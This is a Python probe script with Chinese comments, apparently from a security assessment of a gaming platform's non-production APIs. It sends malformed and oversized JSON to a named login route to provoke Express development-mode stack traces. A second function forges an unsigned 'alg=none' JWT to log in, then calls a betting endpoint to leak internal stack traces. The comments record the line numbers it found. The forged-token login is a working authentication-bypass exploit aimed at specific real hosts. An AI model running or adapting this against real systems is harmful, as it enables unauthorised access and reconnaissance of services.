#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RGS 非生产 API Express development 模式堆栈泄露探测
路径 A：零凭据，仅打公开路由的解析/读流异常。
用法: python3 errprobe.py
只读、零凭据、零业务副作用。
"""
import json
import requests

requests.packages.urllib3.disable_warnings()

HOSTS = [
    "https://api.dev.rgs.rubygames.tech",
    "https://api.test.rgs.rubygames.tech",
    "https://api.staging.rgs.rubygames.tech",
]
PATH = "/platforms/example/login"
HEADERS = {
    "Content-Type": "application/json",
    "User-Agent": ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                   "AppleWebKit/537.36 (KHTML, like Gecko) "
                   "Chrome/130.0.0.0 Safari/537.36"),
}

# 关键判据片段（命中即视为 development 模式泄露）
MARKERS = (
    "SyntaxError: Unexpected end of JSON input",
    "PayloadTooLargeError: request entity too large",
    "/usr/app/node_modules/",
    "body-parser/lib/types/json.js",
    "raw-body/index.js",
)

s = requests.Session()
s.trust_env = False          # 绕过本机系统代理，避免代理错误页污染判定
s.verify = False


def probe(host, name, body):
    url = host + PATH
    try:
        r = s.post(url, data=body, headers=HEADERS, timeout=30)
    except Exception as e:                    # noqa: BLE001
        print(f"[{name}] {url} EXC {e}")
        return None
    hit = [m for m in MARKERS if m in r.text]
    print(f"[{name}] {url} -> {r.status_code} "
          f"{r.headers.get('Content-Type')} {len(r.content)}B "
          f"markers={hit}")
    if hit:
        # 只打印前 1200 字符，够取证
        print("  ---- body head ----")
        print("  " + r.text[:1200].replace("\n", "\n  "))
    return r


for host in HOSTS:
    print(f"=== {host} ===")
    # ① 截断 JSON -> body-parser JSON.parse 抛 SyntaxError
    probe(host, "malformed-json", '{"token":')
    # ② 超大 body -> raw-body 抛 PayloadTooLargeError
    probe(host, "oversized-body", '{"token":"' + "A" * 2_000_000 + '"}')
    # ③ 对照：合法 JSON 但业务字段缺失，应为 400 application/json 业务错误，
    #    不应出现堆栈（用来排除"所有错误都回显"的误判）
    probe(host, "control-empty-json", "{}")


# ---------------------------------------------------------------------------
# 路径 B：应用级（handler）异常堆栈 —— 需要先自建会话（finding 20382 的 alg=none 登录）
# 关键差异：泄露的是 /usr/app/server.js 的精确行号 + 内部类/方法/路由名，
#           而非路径 A 的 node_modules 依赖栈。
# ---------------------------------------------------------------------------
def probe_app_level(host, platform_code, game_code):
    import base64
    import json as _json

    def b64u(b):
        return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

    hdr = b64u(_json.dumps({"alg": "none", "typ": "JWT"}).encode())
    pl = b64u(_json.dumps({"uid": "qa-probe"}).encode())
    unsigned = f"{hdr}.{pl}."          # 第三段为空，注意保留末尾的点

    sess = requests.Session()
    sess.trust_env = False
    sess.verify = False

    r1 = sess.post(f"{host}/platforms/example/login", headers=HEADERS,
                   json={"token": unsigned, "currency": "POINTS",
                         "gameCode": game_code}, timeout=30)
    print(f"[login] {host} -> {r1.status_code} {r1.headers.get('Content-Type')}")
    tok = r1.json().get("sessionToken")
    if not tok:
        print("  no sessionToken, abort app-level probe")
        return

    r2 = sess.post(f"{host}/platforms/{platform_code}/placeBet",
                   headers={**HEADERS, "Authorization": f"Bearer {tok}"},
                   json={"gameCode": game_code, "paytableName": "X",
                         "betAmount": 10, "currency": "POINTS"}, timeout=30)
    print(f"[placeBet] {host} -> {r2.status_code} "
          f"{r2.headers.get('Content-Type')} {len(r2.content)}B")
    print("  " + r2.text[:1500].replace("\n", "\n  "))


# 判据：500 text/html，正文含
#   Error: Method not implemented.
#   at EmulatorScionServiceClient.cancel (/usr/app/server.js:78876:11)
#   at ScionAccountsService.cancel (/usr/app/server.js:79307:58)
#   at BetsService.syncCompleteBetCancel (/usr/app/server.js:79548:55)
#   at BetsService.completeBet (/usr/app/server.js:79468:25)
#   at async BetsController.placeBet (/usr/app/server.js:80147:28)
#   at async BetsRoutes2.routes.handler (/usr/app/server.js:74751:14)
#
# 三环境同构，test/staging 行号不同（构建版本差异）：
#   dev        : 78876 / 79307 / 79548 / 79468 / 80147 / 74751
#   test,staging: 78832 / 79263 / 79504 / 79424 / 80103 / 74724
# 对照：同一 token 打正常路由返回 JSON 200/400，证明只有未捕获路径走 development 错误页。
# for h in HOSTS: probe_app_level(h, "<platformCode>", "<gameCode>")
